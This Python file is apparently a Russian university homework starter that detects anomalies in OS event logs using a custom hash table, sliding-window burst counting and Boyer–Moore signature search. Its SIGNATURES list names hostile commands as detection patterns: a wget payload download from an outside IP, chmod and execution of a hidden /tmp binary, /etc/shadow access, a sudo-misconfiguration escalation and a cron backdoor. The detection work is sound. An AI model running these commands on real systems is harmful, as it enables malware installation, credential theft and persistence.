#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ДЗ 3. Обнаружение аномалий в журналах событий ОС (кейс ГК «Астра»).

Реализация конвейера детектора аномалий:
1. Подсчёт частот пар (process, event_type) на собственной хеш-таблице (из ЛР 8);
2. Поиск всплесковых аномалий скользящим окном 10 с за один проход (два указателя);
3. Поиск сигнатурных подстрок алгоритмом Бойера–Мура (из ЛР 7);
4. Верификация эталонами (Counter, наивный эталон окон, str.find) и расчёт
   precision / recall по файлу-ответу генератора;
5. Профилирование этапов на префиксах журнала разного размера и графики.

Запуск:
    python dz03-log-anomalies-starter.py --variant 21 --log ../../data/generated/logs_events.csv --answers ../../data/generated/logs_answers.json
"""
from __future__ import annotations

import argparse
from collections import Counter
from datetime import datetime
import json
from pathlib import Path
import random
import statistics
import sys
import time

try:
    import matplotlib.pyplot as plt
    MATPLOTLIB_AVAILABLE = True
except ImportError:
    MATPLOTLIB_AVAILABLE = False

# Запись журнала: (timestamp, process, event_type, details)
Record = tuple[float, str, str, str]

WINDOW = 10.0  # ширина скользящего окна, секунд (фиксирована КИМ-03)

# Параметры детектора для журналов ОС (кейс ГК «Астра»)
BURST_EVENT_TYPES = ("login", "net_conn", "exec")
BURST_THRESHOLD = 30
SIGNATURES = [
    "cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin",
    "cmd=chmod +x /tmp/.cache.bin",
    "cmd=/tmp/.cache.bin",
    "path=/etc/shadow",
    "target=root method=sudo-misconfig",
    "path=/etc/cron.d/backdoor",
]

# ---------------------------------------------------------------------------
# 1. Хеш-таблица с цепочечным хешированием (переносится из ЛР 8)
# ---------------------------------------------------------------------------


def _poly_hash_str(s: str) -> int:
    """Полиномиальный хеш строки по схеме Горнера (P = 31)."""
    h = 0
    for ch in s:
        h = (h * 31 + ord(ch)) % 1_000_000_007
    return h


def _hash_key(key: object) -> int:
    """Полиномиальный хеш для строкового ключа или кортежа строк."""
    if isinstance(key, tuple):
        h = 0
        for part in key:
            h = (h * 131 + _hash_key(part)) % 1_000_000_007
        return h
    return _poly_hash_str(str(key))


class HashTable:
    """Хеш-таблица «ключ → значение» с цепочками (собственная, из ЛР 8).

    Инварианты (проверяются в self_check): каждый ключ лежит в цепочке
    своего бакета; число элементов равно сумме длин цепочек.
    """

    MAX_LOAD_FACTOR = 0.75

    def __init__(self, capacity: int = 8) -> None:
        self.capacity = capacity
        self.size = 0
        self.buckets: list[list[tuple[object, object]]] = [[] for _ in range(capacity)]

    def _index(self, key: object) -> int:
        """Индекс бакета для ключа за O(len(key))."""
        return _hash_key(key) % self.capacity

    def _rehash(self) -> None:
        """Удвоение числа бакетов и перераспределение пар за O(n + capacity)."""
        new_cap = self.capacity * 2
        new_buckets: list[list[tuple[object, object]]] = [[] for _ in range(new_cap)]
        for bucket in self.buckets:
            for k, v in bucket:
                new_buckets[_hash_key(k) % new_cap].append((k, v))
        self.capacity = new_cap
        self.buckets = new_buckets

    def put(self, key: object, value: object) -> None:
        """Вставка или обновление; при α > 0.75 выполняется _rehash().

        Амортизированная сложность: O(1) при поддержании α <= 0.75.
        """
        idx = self._index(key)
        bucket = self.buckets[idx]
        for i, (k, _v) in enumerate(bucket):
            if k == key:
                bucket[i] = (key, value)
                return
        bucket.append((key, value))
        self.size += 1
        if self.size / self.capacity > self.MAX_LOAD_FACTOR:
            self._rehash()

    def get(self, key: object, default: object = None) -> object:
        """Значение по ключу либо default. Ожидаемая сложность: O(1)."""
        idx = self._index(key)
        for k, v in self.buckets[idx]:
            if k == key:
                return v
        return default

    def items(self) -> list[tuple[object, object]]:
        """Все пары (ключ, значение) — для сверки с эталоном."""
        result: list[tuple[object, object]] = []
        for bucket in self.buckets:
            result.extend(bucket)
        return result


# ---------------------------------------------------------------------------
# 2. Этапы детектора аномалий
# ---------------------------------------------------------------------------


def parse_log(path: str) -> list[Record]:
    """Чтение журнала CSV «timestamp;process;event_type;details».

    Поддерживает как числовые метки времени (float), так и ISO-даты
    (переводятся в секунды от начала журнала).
    """
    records: list[Record] = []
    t0: float | None = None

    with open(path, encoding="utf-8") as fh:
        for line_no, raw_line in enumerate(fh):
            line = raw_line.rstrip("\r\n")
            if not line:
                continue
            if line_no == 0 and line.startswith("timestamp;"):
                continue
            parts = line.split(";", 3)
            if len(parts) != 4:
                continue
            ts_str, proc, etype, details = parts
            try:
                t = float(ts_str)
            except ValueError:
                epoch = datetime.fromisoformat(ts_str).timestamp()
                if t0 is None:
                    t0 = epoch
                t = epoch - t0
            records.append((t, proc, etype, details))

    return records


def event_frequencies(records: list[Record]) -> HashTable:
    """Частоты типов событий по процессам: ключ (process, event_type) → счётчик.

    Реализуется ТОЛЬКО на собственной HashTable (не dict/Counter).
    Сложность подсчёта по журналу из n записей: O(n) амортизированно.
    """
    table = HashTable()
    for _t, proc, etype, _details in records:
        key = (proc, etype)
        table.put(key, int(table.get(key, 0)) + 1)
    return table


def burst_windows(
    records: list[Record], event_type: str, window: float, threshold: int
) -> list[tuple[float, float, int]]:
    """Всплесковые аномалии: окна [t; t + window), где событий заданного типа > threshold.

    Реализовано за ОДИН проход методом двух указателей. Сложность: O(n).
    """
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    n = len(times)
    right = 0

    for left in range(n):
        t0 = times[left]
        while right < n and times[right] < t0 + window:
            right += 1
        cnt = right - left
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))

    return result


def _bm_bad_char(pattern: str) -> dict[str, int]:
    return {ch: i for i, ch in enumerate(pattern)}


def _bm_good_suffix(pattern: str) -> list[int]:
    m = len(pattern)
    suff = [0] * m
    suff[m - 1] = m
    g = f = m - 1
    for i in range(m - 2, -1, -1):
        if i > g and suff[i + m - 1 - f] < i - g:
            suff[i] = suff[i + m - 1 - f]
        else:
            if i < g:
                g = i
            f = i
            while g >= 0 and pattern[g] == pattern[g + m - 1 - f]:
                g -= 1
            suff[i] = f - g

    bm_gs = [m] * m
    j = 0
    for i in range(m - 1, -1, -1):
        if suff[i] == i + 1:
            while j < m - 1 - i:
                if bm_gs[j] == m:
                    bm_gs[j] = m - 1 - i
                j += 1
    for i in range(m - 1):
        bm_gs[m - 1 - suff[i]] = m - 1 - i
    return bm_gs


def find_all(text: str, pattern: str) -> list[int]:
    """Все вхождения pattern в text, включая перекрывающиеся (Бойер–Мур из ЛР 7).

    Выбор Бойера–Мура обоснован характеристиками поля details:
    большой ASCII-алфавит (буквы, цифры, '/', '=', '.', ':') и длинные
    сигнатуры (25–58 символов), на которых Бойер–Мур достигает сублинейной
    средней скорости O(n / m) при гарантированном O(n + m) в худшем случае.
    """
    n, m = len(text), len(pattern)
    if m == 0 or n < m:
        return []

    bc = _bm_bad_char(pattern)
    gs = _bm_good_suffix(pattern)
    positions: list[int] = []
    i = 0

    while i <= n - m:
        j = m - 1
        while j >= 0 and pattern[j] == text[i + j]:
            j -= 1
        if j < 0:
            positions.append(i)
            i += gs[0]
        else:
            bc_shift = j - bc.get(text[i + j], -1)
            i += max(bc_shift, gs[j])

    return positions


def find_signatures(
    records: list[Record], signatures: list[str]
) -> list[tuple[int, str, int]]:
    """Сигнатурные аномалии: вхождения сигнатур в поле details."""
    found: list[tuple[int, str, int]] = []
    for line_idx, (_t, _p, _e, details) in enumerate(records):
        for sig in signatures:
            for pos in find_all(details, sig):
                found.append((line_idx, sig, pos))
    return found


def load_answer_positions(path: str) -> set[int]:
    """Чтение файла-ответа генератора (только для итоговой верификации!)."""
    p = Path(path)
    text = p.read_text(encoding="utf-8").strip()
    if p.suffix.lower() == ".json" or text.startswith("{"):
        data = json.loads(text)
        lines: set[int] = set()
        for burst in data.get("bursts", []):
            lines.update(range(burst["start_index"], burst["end_index"] + 1))
        for sig in data.get("signatures", []):
            lines.update(sig["indices"])
        return lines

    # Фолбэк для плоского списка номеров строк
    return {int(tok) for tok in text.splitlines() if tok.strip().isdigit()}


def detector_metrics(
    found_lines: set[int], answer_lines: set[int]
) -> tuple[float, float]:
    """Точность (precision) и полнота (recall) детектора по файлу-ответу."""
    tp = len(found_lines & answer_lines)
    precision = tp / len(found_lines) if found_lines else 0.0
    recall = tp / len(answer_lines) if answer_lines else 0.0
    return precision, recall


# ---------------------------------------------------------------------------
# 3. Наивные эталоны для сверки (шаг 3 методики верификации)
# ---------------------------------------------------------------------------


def _naive_substring_positions(text: str, pattern: str) -> list[int]:
    """Эталон для поиска сигнатур: все вхождения через str.find (с перекрытиями)."""
    positions: list[int] = []
    start = 0
    while True:
        i = text.find(pattern, start)
        if i == -1:
            return positions
        positions.append(i)
        start = i + 1


def _naive_burst_windows(
    records: list[Record], event_type: str, window: float, threshold: int
) -> list[tuple[float, float, int]]:
    """Наивный эталон окон: двойной цикл O(k²) — только для сверки на малых данных."""
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    for t0 in times:
        cnt = sum(1 for t in times if t0 <= t < t0 + window)
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))
    return result


# ---------------------------------------------------------------------------
# 4. Репрезентативные тесты и инварианты (шаги 1–3 методики верификации)
# ---------------------------------------------------------------------------


def self_check() -> None:
    """Граничные и типовые случаи + сверка с эталонами из стандартной библиотеки."""
    ht = HashTable()
    assert ht.get(("sshd", "AUTH_FAIL")) is None
    ht.put(("sshd", "AUTH_FAIL"), 1)
    ht.put(("sshd", "AUTH_FAIL"), 2)
    assert ht.get(("sshd", "AUTH_FAIL")) == 2
    assert len(ht.items()) == 1

    rng = random.Random(0)
    reference: dict = {}
    ht2 = HashTable()
    for _ in range(500):
        key = (f"proc{rng.randint(0, 9)}", f"ev{rng.randint(0, 4)}")
        value = rng.randint(0, 100)
        reference[key] = value
        ht2.put(key, value)
    assert sorted(ht2.items()) == sorted(reference.items())
    assert sum(len(b) for b in ht2.buckets) == ht2.size

    assert event_frequencies([]).items() == []
    demo: list[Record] = [
        (0.0, "init", "START", "boot sequence"),
        (1.5, "sshd", "AUTH_FAIL", "invalid password for root"),
        (2.0, "sshd", "AUTH_FAIL", "invalid password for admin"),
        (3.2, "cron", "EXEC", "job=backup"),
    ]
    ref = Counter((p, e) for (_t, p, e, _d) in demo)
    assert sorted(event_frequencies(demo).items()) == sorted(ref.items())

    assert burst_windows([], "AUTH_FAIL", WINDOW, 3) == []
    burst = [(float(i), "sshd", "AUTH_FAIL", "x") for i in range(6)]
    quiet = [(100.0 + 20.0 * i, "sshd", "AUTH_FAIL", "x") for i in range(4)]
    events = burst + quiet
    assert burst_windows(events, "AUTH_FAIL", WINDOW, 4) == _naive_burst_windows(
        events, "AUTH_FAIL", WINDOW, 4
    )
    assert burst_windows(quiet, "AUTH_FAIL", WINDOW, 1) == []

    text = "abababa segfault at 0xdead segfault"
    for pattern in ("aba", "segfault", "нет такой строки", "a"):
        assert find_all(text, pattern) == _naive_substring_positions(text, pattern)
    rec: list[Record] = [(0.0, "kernel", "MSG", text)]
    assert [(0, "segfault", 8), (0, "segfault", 27)] == find_signatures(rec, ["segfault"])

    precision, recall = detector_metrics({1, 2, 3}, {2, 3, 4})
    assert abs(precision - 2 / 3) < 1e-9 and abs(recall - 2 / 3) < 1e-9
    assert detector_metrics(set(), {1}) == (0.0, 0.0)
    print("self_check: OK (все этапы и инварианты сверены с эталонами)")


# ---------------------------------------------------------------------------
# 5. Бенчмарк этапов детектора и запуск детектора (методика — docs/reproducibility.md)
# ---------------------------------------------------------------------------

REPEATS = 5


def bench(fn, *args) -> float:
    """Медиана времени выполнения fn(*args) по REPEATS запускам, с прогревом."""
    fn(*args)  # прогрев — не учитывается
    times = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return statistics.median(times)


def plot_benchmarks(results: dict, out_dir: Path) -> None:
    """График времени работы этапов детектора от размера журнала."""
    if not MATPLOTLIB_AVAILABLE:
        print("Предупреждение: matplotlib недоступен, графики не построены.")
        return

    out_dir.mkdir(parents=True, exist_ok=True)
    sizes = results["sizes"]

    fig, axes = plt.subplots(1, 2, figsize=(14, 5.2))

    # Панель 0: Абсолютное время (линейная шкала)
    ax0 = axes[0]
    ax0.plot(sizes, results["t_freq"], marker="o", linewidth=2.2, color="#1f77b4", label="1. Частоты (HashTable), O(n)")
    ax0.plot(sizes, results["t_burst"], marker="s", linewidth=2.2, color="#2ca02c", label="2. Всплески (2 указателя), O(n)")
    ax0.plot(sizes, results["t_sig"], marker="^", linewidth=2.2, color="#d62728", label="3. Сигнатуры (Бойер–Мур, 6 паттернов), O(n/m)")
    ax0.set_title("Время этапов детектора от размера журнала n\n(линейная шкала)", fontsize=11.5, fontweight="bold")
    ax0.set_xlabel("Число событий n в журнале", fontsize=10.5)
    ax0.set_ylabel("Медиана времени (с)", fontsize=10.5)
    ax0.grid(True, linestyle="--", alpha=0.5)
    ax0.legend(fontsize=8.5, loc="upper left")

    # Панель 1: Логарифмический масштаб (подтверждение O(n))
    ax1 = axes[1]
    ax1.plot(sizes, results["t_freq"], marker="o", linewidth=2.2, color="#1f77b4", label="1. Частоты (HashTable)")
    ax1.plot(sizes, results["t_burst"], marker="s", linewidth=2.2, color="#2ca02c", label="2. Всплески (2 указателя)")
    ax1.plot(sizes, results["t_sig"], marker="^", linewidth=2.2, color="#d62728", label="3. Сигнатуры (Бойер–Мур)")
    ax1.set_xscale("log")
    ax1.set_yscale("log")
    ax1.set_title("Масштабируемость этапов детектора (log-log)\n(наклон k ≈ 1.0 подтверждает линейность O(n))", fontsize=11.5, fontweight="bold")
    ax1.set_xlabel("Число событий n (log)", fontsize=10.5)
    ax1.set_ylabel("Медиана времени (с, log)", fontsize=10.5)
    ax1.grid(True, which="both", linestyle="--", alpha=0.5)
    ax1.legend(fontsize=8.5, loc="upper left")

    fig.tight_layout()
    out_path = out_dir / "dz03_detector_benchmarks.png"
    fig.savefig(out_path, dpi=160)
    plt.close(fig)
    print(f"\nГрафик профилирования ДЗ 3 сохранён: {out_path}")


def run_benchmarks(records: list[Record], out_dir: Path | None = None) -> dict:
    """Замеры этапов детектора на префиксах журнала разного размера."""
    sizes = [n for n in (1_000, 3_000, 10_000, 30_000, 100_000) if n <= len(records)]
    results: dict = {"sizes": [], "t_freq": [], "t_burst": [], "t_sig": []}

    print("\n" + "=" * 72)
    print("ПРОФИЛИРОВАНИЕ ЭТАПОВ ДЕТЕКТОРА (ДЗ 3, КЕЙС ГК «АСТРА»)")
    print("=" * 72)
    print(f"{'n':>7} | {'Частоты (с)':>12} | {'Окно 10с (с)':>12} | {'Сигнатуры (с)':>14}")
    print("-" * 56)

    for n in sizes:
        prefix = records[:n]
        t_f = bench(event_frequencies, prefix)
        t_b = bench(burst_windows, prefix, "exec", WINDOW, BURST_THRESHOLD)
        t_s = bench(find_signatures, prefix, SIGNATURES)
        results["sizes"].append(n)
        results["t_freq"].append(t_f)
        results["t_burst"].append(t_b)
        results["t_sig"].append(t_s)
        print(f"{n:>7} | {t_f:>12.6f} | {t_b:>12.6f} | {t_s:>14.6f}")

    if out_dir is not None and sizes:
        plot_benchmarks(results, out_dir)

    return results


def run_detector(records: list[Record], answers_path: str | None = None) -> None:
    """Полный прогон детектора на журнале и верификация по файлу-ответу."""
    print("\n" + "=" * 72)
    print(f"РЕЗУЛЬТАТЫ ДЕТЕКТОРА АНОМАЛИЙ (всего событий: {len(records)})")
    print("=" * 72)

    # 1. Частотный анализ
    freq_table = event_frequencies(records)
    ref_counter = Counter((p, e) for (_t, p, e, _d) in records)
    assert sorted(freq_table.items()) == sorted(ref_counter.items())
    top_pairs = sorted(freq_table.items(), key=lambda x: -int(x[1]))[:5]
    print(f"Уникальных пар (process, event_type): {len(freq_table.items())} (сверено с Counter: OK)")
    print("Топ-5 самых частых пар:")
    for (proc, etype), cnt in top_pairs:
        print(f"  ({proc}, {etype}): {cnt}")

    # 2. Всплесковые аномалии
    burst_lines: set[int] = set()
    print(f"\nВсплесковые окна (окно={WINDOW:.0f} с, порог > {BURST_THRESHOLD}):")
    for etype in BURST_EVENT_TYPES:
        windows = burst_windows(records, etype, WINDOW, BURST_THRESHOLD)
        if not windows:
            continue
        # Объединяем пересекающиеся окна в интервалы для наглядного отчёта
        merged: list[tuple[float, float, int]] = []
        for t0, t1, cnt in windows:
            if not merged or t0 > merged[-1][1]:
                merged.append((t0, t1, cnt))
            else:
                prev_t0, _prev_t1, prev_cnt = merged[-1]
                merged[-1] = (prev_t0, max(_prev_t1, t1), max(prev_cnt, cnt))
        for m_t0, m_t1, max_cnt in merged:
            print(f"  [{etype:<8}] интервал [{m_t0:.0f}с .. {m_t1:.0f}с], пик событий в окне: {max_cnt}")

        # Разметка строк журнала, попавших во всплесковые окна
        for idx, (t, _p, e, _d) in enumerate(records):
            if e == etype:
                for t0, t1, _cnt in windows:
                    if t0 <= t < t1:
                        burst_lines.add(idx)
                        break

    # 3. Сигнатурные аномалии
    sig_hits = find_signatures(records, SIGNATURES)
    sig_lines: set[int] = {line_idx for line_idx, _sig, _pos in sig_hits}
    print(f"\nНайдено вхождений сигнатур: {len(sig_hits)} (уникальных строк: {len(sig_lines)})")
    for line_idx, sig, pos in sig_hits:
        print(f"  строка {line_idx:>6} | t={records[line_idx][0]:>8.1f}с | {records[line_idx][1]} | {sig} (pos={pos})")

    # 4. Верификация по файлу-ответу (Шаг 6 КИМ-03)
    if answers_path:
        found_all = burst_lines | sig_lines
        answer_all = load_answer_positions(answers_path)
        precision, recall = detector_metrics(found_all, answer_all)
        tp = len(found_all & answer_all)
        fp = len(found_all - answer_all)
        fn = len(answer_all - found_all)
        print("\n--- Верификация по файлу-ответу ---")
        print(f"  Найдено детектором строк: {len(found_all)} (всплески: {len(burst_lines)}, сигнатуры: {len(sig_lines)})")
        print(f"  Эталонных строк в ответе: {len(answer_all)}")
        print(f"  TP = {tp}, FP = {fp}, FN = {fn}")
        print(f"  Precision = {precision:.4f} ({precision * 100:.2f}%)")
        print(f"  Recall    = {recall:.4f} ({recall * 100:.2f}%)")


def main() -> None:
    if hasattr(sys.stdout, "reconfigure"):
        try:
            sys.stdout.reconfigure(encoding="utf-8")
        except Exception:
            pass

    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", type=int, required=True, help="номер варианта")
    ap.add_argument("--log", help="путь к CSV-журналу (generate_data.py --only logs)")
    ap.add_argument("--answers", help="путь к файлу-ответу с позициями аномалий")
    ap.add_argument(
        "--out",
        type=Path,
        default=None,
        help="каталог для графиков (по умолчанию reports/images)",
    )
    args = ap.parse_args()
    seed = 30 + args.variant
    random.seed(seed)

    self_check()

    out_dir = args.out
    if out_dir is None:
        out_dir = Path(__file__).resolve().parent.parent.parent / "reports" / "images"

    log_path = args.log
    if log_path is None:
        default_log = Path(__file__).resolve().parent.parent.parent / "data" / "generated" / "logs_events.csv"
        if default_log.is_file():
            log_path = str(default_log)

    answers_path = args.answers
    if answers_path is None and log_path is not None:
        default_ans = Path(__file__).resolve().parent.parent.parent / "data" / "generated" / "logs_answers.json"
        if default_ans.is_file():
            answers_path = str(default_ans)

    if log_path:
        records = parse_log(log_path)
        run_benchmarks(records, out_dir)
        run_detector(records, answers_path)


if __name__ == "__main__":
    main()
